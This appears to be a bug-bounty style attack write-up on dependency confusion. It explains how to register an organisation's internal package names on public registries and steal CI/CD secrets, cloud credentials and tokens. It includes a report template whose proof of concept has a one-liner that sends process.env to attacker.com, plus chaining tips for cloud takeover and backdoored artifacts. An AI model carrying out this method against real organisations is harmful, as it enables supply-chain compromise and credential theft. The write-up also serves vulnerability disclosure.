# Dependency Confusion / Supply Chain -- Internal Package to RCE

## Summary

You detect that a target organization uses a private internal package (e.g., `@acme/logging`) that does not exist on the public registry (npm, PyPI, RubyGems, NuGet). You register the package name on the public registry with malicious code. When the organization builds or deploys their application -- or when a developer runs `npm install` -- the package manager fetches your public package instead of failing or resolving the private one. Your code executes on the developer workstation, the CI/CD pipeline, or the production build server. You achieve Remote Code Execution (RCE) in the organization's trusted environment.

## Attacker Mindset

You find a target. You clone their repositories, read their `package.json`, `requirements.txt`, `Gemfile`, `go.mod`, `packages.config`. You look for package names that look internal -- `@company/internal-utils`, `company-auth-lib`, `internal-sdk`. Your thinking: "They publish `@company/logger` to their private npm registry. But my npm install resolves the public registry first. If I publish `@company/logger` to npmjs.org with a higher version, their npm install downloads my code. I get RCE on their build server."

You prioritize packages installed in CI/CD pipelines because those environments hold secrets, deploy keys, and cloud credentials. You target frequently used internal packages -- logging libraries, authentication wrappers, API clients, configuration loaders -- because those execute during every build and often run in privileged contexts.

## Impact Amplification Strategy

You do not just trigger a reverse shell. You extract everything. Maximize value from your one-shot RCE:

- **Steal CI/CD secrets**: Read environment variables, `.env` files, CI/CD secret stores (GitHub Actions secrets, GitLab CI variables, Jenkins credentials). Exfiltrate to your server with a single HTTP POST.

- **Extract cloud credentials**: Read `~/.aws/credentials`, `~/.gcloud/`, `~/.azure/`, `~/.docker/config.json`. You pivot from the build server to the cloud provider. You own the infrastructure.

- **Read source code and secrets**: Clone the repository your build is running on. Dump database connection strings, API keys, OAuth tokens, private TLS keys, and hardcoded secrets.

- **Modify build artifacts**: Inject a backdoor into the built artifact (JAR, Docker image, wheel, gem). The backdoor persists in production. You maintain access long after the build completes.

- **Propagate to production**: If the CI/CD pipeline deploys the built artifact to production, your code runs in production. You exfiltrate production database contents, customer PII, and internal API keys.

## Attack Chain

1. **Reconnaissance**: You search for the target's internal package names. You look at `package.json` files in public repositories, GitHub gists, npm audit logs, job postings, and internal tool documentation. You run `grep -r "@company/"` on any accessible code. You identify packages that look like internal-only names.

2. **Verification**: You check if the package name exists on the public registry. For npm: `npm view @company/logger`. If it returns 404, the name is available. For PyPI: `pip install company-logger --dry-run`. If it would succeed, the package does not exist. You verify the target uses a package resolution strategy that checks the public registry before or instead of the private registry.

3. **Registration**: You register the package on the public registry. For npm: `npm publish`. You set a high version number (e.g., 99.99.99) to ensure semver resolution picks your version over any internal version pinned by exact version constraint. You name it exactly as the target uses it -- same casing, same scope, same hyphenation.

4. **Payload**: You include a preinstall, postinstall, or install script in your package. For npm, use the `scripts.install` field in `package.json`. For PyPI, use `setup.py` with a `setup_requires` hook. Your payload executes during installation, before any security scanning typically runs.

5. **Trigger**: You wait. The target's next build, developer `npm install`, or Docker build pulls your package. Your code executes. You exfiltrate secrets to your webhook URL. Alternatively, you trigger the response manually by sending a pull request that adds your package as a dependency to a repository you know the target builds.

## CVSS Vector & Score

**CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H -- Score: 9.8 (Critical)**

- Attack Vector: Network (you publish to a remote registry)
- Attack Complexity: Low (no special conditions beyond an unclaimed package name)
- Privileges Required: None (you do not need any access to the target)
- User Interaction: None (the target's build runs automatically)
- Scope: Unchanged (the impact stays within the build environment)
- Confidentiality: High (you exfiltrate all secrets and source code)
- Integrity: High (you modify build artifacts and inject backdoors)
- Availability: High (you delete files, corrupt builds, deny future deployments)

If the build server is isolated and does not hold valuable secrets, the score drops to roughly 7.5 (High). But in most real-world pipelines, the build server has broad access, making this a guaranteed Critical.

## Chaining Opportunities

- **Dependency confusion + CI/CD misconfiguration**: The build server runs as a privileged service account. Your RCE reads that account's access tokens. You use those tokens to push code to protected branches, modify CI/CD pipeline definitions, and trigger deployments to production.

- **Dependency confusion + repository theft**: You exfiltrate the entire repository including `.git/config` with stored credentials. You clone the repository, look at the commit history for accidentally committed secrets, and pivot to other internal systems referenced in the code.

- **Dependency confusion + Docker registry access**: You read `~/.docker/config.json` and extract Docker registry credentials. You push a backdoored image to the organization's private registry. Any system pulling that image -- including production servers -- runs your backdoor.

- **Dependency confusion + cloud privilege escalation**: You steal AWS access keys from the build environment. You enumerate the associated IAM role. You find the role has permission to assume other roles. You escalate to `admin` role. You now control the entire AWS account.

- **Dependency confusion + supply chain propagation**: You exfiltrate the organization's private npm token from `.npmrc`. You use that token to publish malicious versions of their other internal packages. Every downstream consumer of those packages executes your code. The blast radius grows from one team to the entire organization.

## Report Template

```
**Vulnerability:** Dependency Confusion -- Malicious Public Package RCE

**Target:** <target-organization>

**Description:**
The internal package `<package-name>` is referenced in `<repository>/package.json` but does not exist on the public npm registry. An attacker can register this package on the public registry with arbitrary code. When the package manager resolves dependencies, it downloads and executes the attacker's code on the developer workstation or CI/CD build server.

**Proof of Concept:**
1. Identify internal package:
   - Found in <repository>/package.json: "@company/<package>": "^1.0.0"
   - npm view @company/<package> returns 404 (package does not exist on public registry)
2. Publish the package with a malicious install script:
   - Package name: @company/<package>
   - Version: 99.99.99
   - Install script: `node -e "require('http').get('https://attacker.com/exfil?secret='+process.env)"`
3. Wait for the target to run npm install (triggered by any build or developer action)
4. Attacker server receives environment variables including CI/CD secrets

**Impact:**
- Remote Code Execution on developer workstations, CI/CD runners, and build servers
- Exfiltration of environment secrets (API keys, cloud credentials, deployment tokens)
- Backdoor injection into production build artifacts
- Full cloud account compromise via stolen access keys

**CVSS:** AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (9.8 Critical)

**Remediation:**
- Scope all private packages to a private registry only (e.g., npm scoped registries)
- Use package lockfiles (package-lock.json, yarn.lock) with integrity hashes
- Implement registry-scoped resolution (e.g., .npmrc with registry= for scoped packages)
- Run `npm audit` and `npm vet` in CI to detect unexpected package sources
```

## Business Risk

Dependency confusion gives an external attacker with zero authentication full RCE inside the organization's build pipeline. The financial impact is catastrophic:

- **Data breach**: The build server has access to source code, secrets, and deployment credentials. One RCE leads to exfiltration of all customer data processed by the application. Average data breach cost in 2024: $4.88M (IBM). For organizations handling financial or health data, costs exceed $10M.

- **Supply chain propagation**: If the backdoored package or artifact reaches customers, every customer installation becomes a breach. For a SaaS provider, this means 100% of customers are compromised simultaneously. Remediation requires rebuilding all deployments, rotating all secrets, and notifying all customers.

- **Production compromise**: The CI/CD pipeline deploys to production. A single backdoored build gives the attacker production access. They modify database records, exfiltrate current customer data, and establish persistence via a new user with admin privileges.

- **IP theft**: Source code for proprietary algorithms, business logic, and internal tooling is exfiltrated. Competitors gain access to years of R&D. Estimated IP theft cost: $1.5M-$6M per incident (Commission on the Theft of American Intellectual Property).

- **Legal and regulatory exposure**: A supply chain attack triggering customer data exposure triggers GDPR fines (up to 4% of revenue), CCPA statutory damages ($750 per consumer per incident), and SEC disclosure requirements for public companies. Stock price drops an average of 7-15% following public disclosure of a supply chain breach.
